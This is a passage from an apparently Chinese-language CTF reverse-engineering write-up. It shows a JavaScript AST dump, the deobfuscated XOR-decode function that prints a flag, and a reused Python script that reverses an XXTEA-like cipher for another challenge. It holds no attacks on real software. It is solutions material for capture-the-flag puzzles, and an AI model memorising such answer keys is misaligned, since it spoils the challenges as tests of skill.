                  "type": "FunctionDeclaration",
                  "start": 19,
                  "end": 216,
                  "id": {
                    "type": "Identifier",
                    "start": 28,
                    "end": 36,
                    "name": "ezdecode"
                  },
                  "expression": false,
                  "generator": false,
                  "async": false,
                  "params": [
                    {
                      "type": "Identifier",
                      "start": 37,
                      "end": 41,
                      "name": "flag"
                    },
                    {
                      "type": "Identifier",
                      "start": 43,
                      "end": 46,
                      "name": "key"
                    }
                  ],
                  "body": {
                    "type": "BlockStatement",
                    "start": 48,
                    "end": 216,
                    "body": [
                      {
                        "type": "VariableDeclaration",
                        "start": 58,
                        "end": 88,
                        "declarations": [
                          {
                            "type": "VariableDeclarator",
                            "start": 62,
                            "end": 87,
                            "id": {
                              "type": "Identifier",
                              "start": 62,
                              "end": 70,
                              "name": "arr_data"
                            },
                            "init": {
                              "type": "CallExpression",
                              "start": 73,
                              "end": 87,
                              "callee": {
                                "type": "MemberExpression",
                                "start": 73,
                                "end": 83,
                                "object": {
                                  "type": "Identifier",
                                  "start": 73,
                                  "end": 77,
                                  "name": "flag"
                                },
                                "property": {
                                  "type": "Identifier",
                                  "start": 78,
                                  "end": 83,
                                  "name": "split"
                                },
                                "computed": false,
                                "optional": false
                              },
                              "arguments": [
                                {
                                  "type": "Literal",
                                  "start": 84,
                                  "end": 86,
                                  "value": "",
                                  "raw": "''"
                                }
                              ],
                              "optional": false
                            }
                          }
                        ],
                        "kind": "var"
                      },
                      {
                        "type": "ReturnStatement",
                        "start": 97,
                        "end": 210,
                        "argument": {
                          "type": "CallExpression",
                          "start": 104,
                          "end": 209,
                          "callee": {
                            "type": "MemberExpression",
                            "start": 104,
                            "end": 205,
                            "object": {
                              "type": "CallExpression",
                              "start": 104,
                              "end": 200,
                              "callee": {
                                "type": "MemberExpression",
                                "start": 104,
                                "end": 116,
                                "object": {
                                  "type": "Identifier",
                                  "start": 104,
                                  "end": 112,
                                  "name": "arr_data"
                                },
                                "property": {
                                  "type": "Identifier",
                                  "start": 113,
                                  "end": 116,
                                  "name": "map"
                                },
                                "computed": false,
                                "optional": false
                              },
                              "arguments": [
                                {
                                  "type": "ArrowFunctionExpression",
                                  "start": 117,
                                  "end": 199,
                                  "id": null,
                                  "expression": false,
                                  "generator": false,
                                  "async": false,
                                  "params": [
                                    {
                                      "type": "Identifier",
                                      "start": 117,
                                      "end": 118,
                                      "name": "i"
                                    }
                                  ],
                                  "body": {
                                    "type": "BlockStatement",
                                    "start": 122,
                                    "end": 199,
                                    "body": [
                                      {
                                        "type": "ReturnStatement",
                                        "start": 136,
                                        "end": 189,
                                        "argument": {
                                          "type": "CallExpression",
                                          "start": 143,
                                          "end": 188,
                                          "callee": {
                                            "type": "MemberExpression",
                                            "start": 143,
                                            "end": 162,
                                            "object": {
                                              "type": "Identifier",
                                              "start": 143,
                                              "end": 149,
                                              "name": "String"
                                            },
                                            "property": {
                                              "type": "Identifier",
                                              "start": 150,
                                              "end": 162,
                                              "name": "fromCharCode"
                                            },
                                            "computed": false,
                                            "optional": false
                                          },
                                          "arguments": [
                                            {
                                              "type": "BinaryExpression",
                                              "start": 163,
                                              "end": 187,
                                              "left": {
                                                "type": "CallExpression",
                                                "start": 163,
                                                "end": 177,
                                                "callee": {
                                                  "type": "MemberExpression",
                                                  "start": 163,
                                                  "end": 175,
                                                  "object": {
                                                    "type": "Identifier",
                                                    "start": 163,
                                                    "end": 164,
                                                    "name": "i"
                                                  },
                                                  "property": {
                                                    "type": "Identifier",
                                                    "start": 165,
                                                    "end": 175,
                                                    "name": "charCodeAt"
                                                  },
                                                  "computed": false,
                                                  "optional": false
                                                },
                                                "arguments": [],
                                                "optional": false
                                              },
                                              "operator": "^",
                                              "right": {
                                                "type": "BinaryExpression",
                                                "start": 180,
                                                "end": 187,
                                                "left": {
                                                  "type": "Identifier",
                                                  "start": 180,
                                                  "end": 183,
                                                  "name": "key"
                                                },
                                                "operator": "+",
                                                "right": {
                                                  "type": "Literal",
                                                  "start": 186,
                                                  "end": 187,
                                                  "value": 1,
                                                  "raw": "1"
                                                }
                                              }
                                            }
                                          ],
                                          "optional": false
                                        }
                                      }
                                    ]
                                  }
                                }
                              ],
                              "optional": false
                            },
                            "property": {
                              "type": "Identifier",
                              "start": 201,
                              "end": 205,
                              "name": "join"
                            },
                            "computed": false,
                            "optional": false
                          },
                          "arguments": [
                            {
                              "type": "Literal",
                              "start": 206,
                              "end": 208,
                              "value": "",
                              "raw": "''"
                            }
                          ],
                          "optional": false
                        }
                      }
                    ]
                  }
                },
                {
                  "type": "VariableDeclaration",
                  "start": 221,
                  "end": 238,
                  "declarations": [
                    {
                      "type": "VariableDeclarator",
                      "start": 225,
                      "end": 237,
                      "id": {
                        "type": "Identifier",
                        "start": 225,
                        "end": 228,
                        "name": "$_a"
                      },
                      "init": {
                        "type": "CallExpression",
                        "start": 231,
                        "end": 237,
                        "callee": {
                          "type": "Identifier",
                          "start": 231,
                          "end": 235,
                          "name": "test"
                        },
                        "arguments": [],
                        "optional": false
                      }
                    }
                  ],
                  "kind": "var"
                },
                {
                  "type": "ExpressionStatement",
                  "start": 243,
                  "end": 258,
                  "expression": {
                    "type": "AssignmentExpression",
                    "start": 243,
                    "end": 258,
                    "operator": "-=",
                    "left": {
                      "type": "Identifier",
                      "start": 243,
                      "end": 246,
                      "name": "$_a"
                    },
                    "right": {
                      "type": "BinaryExpression",
                      "start": 250,
                      "end": 258,
                      "left": {
                        "type": "Literal",
                        "start": 250,
                        "end": 254,
                        "value": 1145,
                        "raw": "1145"
                      },
                      "operator": "*",
                      "right": {
                        "type": "Literal",
                        "start": 255,
                        "end": 258,
                        "value": 100,
                        "raw": "100"
                      }
                    }
                  }
                },
                {
                  "type": "ExpressionStatement",
                  "start": 263,
                  "end": 273,
                  "expression": {
                    "type": "AssignmentExpression",
                    "start": 263,
                    "end": 273,
                    "operator": "+=",
                    "left": {
                      "type": "Identifier",
                      "start": 263,
                      "end": 266,
                      "name": "$_a"
                    },
                    "right": {
                      "type": "Literal",
                      "start": 270,
                      "end": 273,
                      "value": 11,
                      "raw": "0xb"
                    }
                  }
                },
                {
                  "type": "ExpressionStatement",
                  "start": 278,
                  "end": 335,
                  "expression": {
                    "type": "CallExpression",
                    "start": 278,
                    "end": 334,
                    "callee": {
                      "type": "MemberExpression",
                      "start": 278,
                      "end": 289,
                      "object": {
                        "type": "Identifier",
                        "start": 278,
                        "end": 285,
                        "name": "console"
                      },
                      "property": {
                        "type": "Identifier",
                        "start": 286,
                        "end": 289,
                        "name": "log"
                      },
                      "computed": false,
                      "optional": false
                    },
                    "arguments": [
                      {
                        "type": "CallExpression",
                        "start": 290,
                        "end": 333,
                        "callee": {
                          "type": "Identifier",
                          "start": 290,
                          "end": 298,
                          "name": "ezdecode"
                        },
                        "arguments": [
                          {
                            "type": "Literal",
                            "start": 299,
                            "end": 327,
                            "value": "OTYN\\a[inE+iEl.hcEo)ivo+g",
                            "raw": "'OTYN\\\\a[inE+iEl.hcEo)ivo+g'"
                          },
                          {
                            "type": "Identifier",
                            "start": 329,
                            "end": 332,
                            "name": "$_a"
                          }
                        ],
                        "optional": false
                      }
                    ],
                    "optional": false
                  }
                }
              ]
            }
          },
          "arguments": [],
          "optional": false
        }
      },
      {
        "type": "FunctionDeclaration",
        "start": 342,
        "end": 379,
        "id": {
          "type": "Identifier",
          "start": 351,
          "end": 355,
          "name": "test"
        },
        "expression": false,
        "generator": false,
        "async": false,
        "params": [],
        "body": {
          "type": "BlockStatement",
          "start": 357,
          "end": 379,
          "body": [
            {
              "type": "ReturnStatement",
              "start": 363,
              "end": 377,
              "argument": {
                "type": "Literal",
                "start": 370,
                "end": 376,
                "value": 114514,
                "raw": "114514"
              }
            }
          ]
        }
      }
    ],
    "sourceType": "module"
  });

console.log(t)
```

![image-20221117155055390](./images/66.webp)

直接运行就完事了

```javascript
(function () {
    function ezdecode(flag, key) {
        var arr_data = flag.split('');
        return arr_data.map(i => {
            return String.fromCharCode(i.charCodeAt() ^ key + 1);
        }).join('');
    }
    var $_a = test();
    $_a -= 1145 * 100;
    $_a += 11;
    console.log(ezdecode('OTYN\\a[inE+iEl.hcEo)ivo+g', $_a));
}());
function test() {
    return 114514;
}
```

![image-20221117155144306](./images/67.webp)

### 今天喝茶，明天上班

直接无语了，Dest0g3招新赛的原题，flag都没改。。wp网上一搜一大把，随便找个佬脚本拿来跑

```python
from libnum import s2n,n2s
c = bytes.fromhex('0323222F3688FD4321E85B65311E3BA64BB8DC888019846F97722126AD64EEBB88044D062F26E56B814BF573')

delta = 0x66403319 ^ 0x12345678

del_arr = n2s(delta)[::-1]
p = []
for i in del_arr:
    if i&0x80 != 0:
        p.append(i+0xffffff)
    else:
        p.append(i)
del_arr = p
print(','.join([hex(i) for i in del_arr]))

tab = [delta*(i+1)& 0xffffffff for i in range(10)]
print(",".join([hex(i) for i in tab]))

def decrypt(c):
    flag = [s2n(c[i: i+4][::-1]) for i in range(0, len(c), 4)]
    for i in range(9,-1,-1):  #10轮加密
        v10 = tab[i]
        v7 = (v10>>2)&3
        #print(hex(v10))
        for j in range(10,-1,-1): #11组 * 4
            i_big = (j+1)%11
            i_small = (j-1)%11
            v11 = flag[i_small]
            v12 = flag[i_big]
            v3 = ((v11 ^ del_arr[v7 ^ j & 3])+(v12 ^ v10) ) ^ ((((v11<<4) &0xffffffff)^ (v12 >> 3))+(((v12<<2)&0xffffffff) ^ (v11 >> 6)))
            flag[j] = (flag[j] - v3)&0xffffffff
        print(",".join([hex(i)[2:] for i in flag]))
    m = b''
    for i in flag:
        m +=n2s(i)[::-1]
    print(m)

def encrypt(c):
    flag = [s2n(c[i: i+4][::-1]) for i in range(0, len(c), 4)]
    for i in range(10):  #10轮加密
        v10 = tab[i]
        v7 = (v10>>2)&3
        #print(hex(v10))
        for j in range(11): #11组 * 4
            i_big = (j+1)%11
            i_small = (j-1)%11
            v11 = flag[i_small]
            v12 = flag[i_big]
            v3 = ((v11 ^ del_arr[v7 ^ j & 3])+(v12 ^ v10) ) ^ ((((v11<<4) &0xffffffff)^ (v12 >> 3))+(((v12<<2)&0xffffffff) ^ (v11 >> 6)))
            flag[j] = (flag[j] + v3)&0xffffffff
        print(",".join([hex(i)[2:] for i in flag]))
    m = b''
    for i in flag:
        m +=n2s(i)[::-1]
    print(m)
    return m

decrypt(c)
```

![image-20221118120746555](./images/68.webp)
